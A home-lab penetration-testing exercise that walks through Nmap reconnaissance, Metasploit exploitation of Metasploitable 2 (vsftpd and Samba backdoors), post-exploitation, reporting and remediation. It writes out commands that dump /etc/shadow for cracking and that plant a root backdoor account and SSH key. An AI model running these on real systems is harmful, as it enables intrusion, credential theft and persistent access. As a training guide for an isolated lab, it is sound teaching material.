# Project 06 — Home Lab Penetration Test (End-to-End)

> **MarkKings Group LLC | By Akam Dasi**
> **Difficulty:** ★★★ Advanced | **Estimated Time:** 8–12 Hours

---

## Scenario

You have been hired as a junior penetration tester at MarkKings Group LLC. A client has requested a structured internal network penetration test against their legacy server infrastructure. Your lab simulates this engagement using Kali Linux as the attacker machine and Metasploitable 2 as the intentionally vulnerable target. You will follow the Penetration Testing Execution Standard (PTES) methodology from reconnaissance through reporting and remediation validation.

---

## Learning Objectives

By completing this project you will be able to:
- Perform structured network reconnaissance using Nmap
- Identify exploitable vulnerabilities with Nmap scripts
- Exploit a critical vulnerability using Metasploit Framework
- Escalate privileges and perform post-exploitation activities
- Document findings in a professional pentest report following PTES
- Perform remediation validation (re-test after patching)

---

## Prerequisites

| Requirement | Details |
|---|---|
| Attacker VM | Kali Linux 2024.x |
| Target VM | Metasploitable 2 |
| Network | Both VMs on same VirtualBox Host-Only network |
| RAM | 2 GB for Kali + 512 MB for Metasploitable 2 |
| Knowledge | Basic Linux, TCP/IP, understanding of exploits |

> **CRITICAL SAFETY NOTE:** Metasploitable 2 is intentionally vulnerable. NEVER expose it to the internet or connect it to a network with other systems. Use Host-Only networking ONLY.

---

## Lab Setup

### Step 1 — Download and Import Metasploitable 2

1. Download from: https://sourceforge.net/projects/metasploitable/
2. Extract the `.zip` file — you'll find a `.vmdk` file
3. In VirtualBox: **New > Linux > Ubuntu 64-bit**
   - RAM: 512 MB
   - **Do NOT create a new disk** — attach the existing `.vmdk`
4. Set **Network Adapter** to **Host-Only Adapter** (same network as Kali)
5. Start the VM — default login: `msfadmin` / `msfadmin`

### Step 2 — Configure Both VMs on Host-Only Network

In VirtualBox:
1. **File > Host Network Manager** — Create a Host-Only Network (e.g., `192.168.56.0/24`)
2. Set both Kali and Metasploitable 2 adapters to this Host-Only network
3. Find Metasploitable 2's IP: `ifconfig` (usually `192.168.56.101`)
4. Find Kali's IP: `ip addr` (usually `192.168.56.102` or similar)
5. Test connectivity: `ping 192.168.56.101` from Kali

### Step 3 — Verify Starting Conditions

From Kali, confirm you can reach Metasploitable but NOT the internet from Metasploitable:
```bash
ping 192.168.56.101   # Should succeed (Metasploitable)
# From Metasploitable: ping 8.8.8.8  # Should fail (no internet)
```

---

## Project Steps

### Step 1 — Reconnaissance (Passive + Active)

Run the automated recon script:
```bash
chmod +x scripts/recon.sh
sudo ./scripts/recon.sh 192.168.56.101
```

Or manually:

**Host Discovery:**
```bash
sudo nmap -sn 192.168.56.0/24
```

**Service/Version Scan:**
```bash
sudo nmap -sV -sC -O -T4 192.168.56.101 -oN recon-sV.txt
```

**Full Port Scan:**
```bash
sudo nmap -p- -T4 192.168.56.101 -oN recon-allports.txt
```

**Expected Output:** A list of open ports with service versions. Metasploitable 2 should show 20+ open ports including FTP, SSH, Telnet, HTTP, Samba, MySQL, VNC.

---

### Step 2 — Vulnerability Analysis

```bash
sudo nmap --script vuln 192.168.56.101 -oN vuln-scan.txt
```

Targeted vulnerability scripts:
```bash
# Check for vsftpd backdoor
sudo nmap --script ftp-vsftpd-backdoor -p 21 192.168.56.101

# Check for SMB vulnerabilities
sudo nmap --script smb-vuln-ms17-010,smb-vuln-cve2009-3103 -p 445 192.168.56.101

# Check for HTTP vulnerabilities
sudo nmap --script http-vuln* -p 80 192.168.56.101
```

**Expected Output:** Vulnerability findings including CVE numbers. Metasploitable 2 will show multiple critical vulnerabilities including the vsftpd 2.3.4 backdoor.

---

### Step 3 — Exploitation (Metasploit)

**Target Vulnerability:** vsftpd 2.3.4 Backdoor (CVE-2011-2523)

```bash
# Launch Metasploit
msfconsole -q

# Search for the vsftpd module
msf6 > search vsftpd
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor

# Configure options
msf6 exploit(vsftpd_234_backdoor) > set RHOSTS 192.168.56.101
msf6 exploit(vsftpd_234_backdoor) > set RPORT 21
msf6 exploit(vsftpd_234_backdoor) > show options

# Launch the exploit
msf6 exploit(vsftpd_234_backdoor) > exploit
```

**Expected Output:**
```
[+] 192.168.56.101:21 - Backdoor service has been spawned, handling...
[+] 192.168.56.101:21 - UID: uid=0(root) gid=0(root)
[*] Found shell.
```

**Alternative exploit — Samba usermap_script (CVE-2007-2447):**
```bash
msf6 > use exploit/multi/samba/usermap_script
msf6 > set RHOSTS 192.168.56.101
msf6 > exploit
```

---

### Step 4 — Post-Exploitation

Once you have a shell (run as root on Metasploitable):

```bash
# Who am I?
id
whoami

# System info
uname -a
cat /etc/os-release

# Network configuration
ifconfig
netstat -tlnp

# Password hashes
cat /etc/shadow
# Copy these for offline cracking demo with john or hashcat

# Other users and their home directories
cat /etc/passwd
ls /home/

# Installed packages and versions (for vuln research)
dpkg -l | head -30
```

**Save a copy of /etc/shadow** for the offline password cracking section.

For offline hash cracking (optional lab extension):
```bash
john shadow.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

---

### Step 5 — Establish Persistence (Lab Only)

```bash
# Create backdoor account (lab demo — remove when done)
echo "backdoor:x:0:0::/root:/bin/bash" >> /etc/passwd
echo "backdoor:$(openssl passwd -1 password123):18000:0:99999:7:::" >> /etc/shadow

# Add SSH authorized key
mkdir -p /root/.ssh
echo "YOUR_KALI_PUBLIC_KEY" >> /root/.ssh/authorized_keys

# Clean up after lab: remove the backdoor account
# sed -i '/backdoor/d' /etc/passwd /etc/shadow
```

> **Lab cleanup:** Always remove persistence mechanisms when done. Run: `sed -i '/backdoor/d' /etc/passwd /etc/shadow`

---

### Step 6 — Write the Pentest Report

Using `solutions/pentest-report-template.md`:

Document all findings using `solutions/findings-template.md` for each:

| Finding | CVSS | Priority |
|---|---|---|
| vsftpd 2.3.4 Backdoor | 10.0 (Critical) | 1 |
| Samba usermap_script RCE | 10.0 (Critical) | 1 |
| Default/Weak Credentials | 9.0 (Critical) | 1 |
| Telnet Service Enabled | 7.5 (High) | 2 |
| Unencrypted Services (FTP, Telnet, HTTP) | 7.0 (High) | 2 |

---

### Step 7 — Remediation Validation

Apply remediations on Metasploitable (lab only):
```bash
# Disable vsftpd
service vsftpd stop

# Change default passwords
passwd msfadmin

# Disable unnecessary services
service telnetd stop
service bindshell stop
```

Re-run the original Nmap vulnerability scan and confirm findings are resolved:
```bash
sudo nmap --script ftp-vsftpd-backdoor -p 21 192.168.56.101
# Expected: Script should no longer detect the backdoor
```

---

## Expected Deliverables

- [ ] Nmap scan output files (recon-sV.txt, vuln-scan.txt)
- [ ] Screenshots of exploitation (shell obtained, `id` output showing root)
- [ ] /etc/passwd and /etc/shadow copies (for offline cracking demo)
- [ ] Completed pentest report (`solutions/pentest-report-template.md`)
- [ ] At least 3 individual findings documented (`solutions/findings-template.md`)
- [ ] Remediation validation scan results

---

## Common Troubleshooting

| Problem | Solution |
|---|---|
| Can't ping Metasploitable | Verify both VMs on same Host-Only adapter; check adapter name matches |
| vsftpd exploit fails | Metasploitable must be freshly started; try restarting vsftpd: `service vsftpd restart` |
| Metasploit module not found | Update Metasploit: `msfupdate` or `apt upgrade metasploit-framework` |
| Shell drops immediately | vsftpd backdoor is unstable; try the Samba exploit as alternative |
| Nmap scan shows no ports | Confirm target IP with `arp-scan -I eth0 --localnet` |

---

## References

- [Metasploitable 2 Setup Guide](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Pentest Execution Standard (PTES)](http://www.pentest-standard.org/)
- [Metasploit Unleashed](https://www.offsec.com/metasploit-unleashed/)
- [CVE-2011-2523 vsftpd Backdoor](https://nvd.nist.gov/vuln/detail/CVE-2011-2523)
- [CVSS 3.1 Calculator](https://www.first.org/cvss/calculator/3.1)
- [NIST Pentest Guide SP 800-115](https://csrc.nist.gov/publications/detail/sp/800-115/final)

---

*MarkKings Group LLC | By Akam Dasi | Project 06 — Home Lab Penetration Test*
